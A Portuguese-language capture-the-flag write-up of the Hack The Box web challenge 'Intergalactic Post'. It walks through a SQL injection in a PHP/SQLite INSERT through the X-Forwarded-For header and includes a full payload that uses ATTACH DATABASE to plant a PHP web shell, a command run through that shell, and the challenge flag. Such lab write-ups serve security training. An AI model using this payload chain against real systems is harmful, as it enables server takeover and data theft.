k# Challenge - Intergalactic Post

**Categoria:** Web  
**Dificuldade:** Very Easy  
**Vulnerabilidade:** SQL Injection → RCE

## 1. Análise do código-fonte

Neste challenge também temos acesso ao código-fonte da aplicação. Durante a análise, encontramos uma vulnerabilidade na função responsável por cadastrar novos inscritos:

```php
public function subscribeUser($ip_address, $email)
{
    return $this->db->exec("INSERT INTO subscribers (ip_address, email) VALUES('$ip_address', '$email')");
}
```

O problema está na interpolação direta das variáveis `$ip_address` e `$email` na query, sem utilização de prepared statements ou parametrização.

Como se trata de um `INSERT`, uma possibilidade seria utilizar subconsultas para manipular os valores inseridos. Entretanto, o campo `email` possui validação tanto no frontend quanto no backend, dificultando sua exploração.

Analisando o código, encontramos outra possibilidade: o endereço IP é obtido através da header `X-Forwarded-For`, caso ela esteja presente:

```php
public function getSubscriberIP(){
    if (array_key_exists('HTTP_X_FORWARDED_FOR', $_SERVER)){
        return $_SERVER["HTTP_X_FORWARDED_FOR"];
    }
    // ...
}
```

Dessa forma, podemos controlar o valor de `ip_address` através dessa header e utilizá-lo para injetar comandos SQL.

## 2. Exploração

A aplicação utiliza SQLite. Uma possibilidade de exploração nesse cenário é utilizar o comando `ATTACH DATABASE`, que permite criar um novo banco de dados em um arquivo no sistema de arquivos, desde que o processo tenha permissão de escrita.

A ideia é utilizar essa funcionalidade para criar um arquivo PHP dentro do diretório web acessível pela aplicação, possibilitando a execução remota de comandos (RCE).

Para isso, utilizei o seguinte payload na header `X-Forwarded-For`:

```http
X-Forwarded-For: 1.1.1.1', 'davizin@gmail.com'); ATTACH DATABASE '/www/shell.php' AS s; CREATE TABLE s.p (d text); INSERT INTO s.p (d) VALUES ('<?php system($_GET["cmd"]); ?>');//
```

O payload encerra o `INSERT` original, executa o `ATTACH DATABASE` e cria uma tabela contendo o código PHP da web shell.

Com o arquivo criado, basta acessá-lo e passar comandos através do parâmetro `cmd`:

```http
http://154.57.164.77:30523/shell.php?cmd=cat%20/flag.txt
```

Assim, conseguimos executar comandos no servidor e ler o conteúdo do arquivo da flag.

## 3. Flag

```text
HTB{inj3ct3d_th3_in3vit4bl3_tru7h}
```
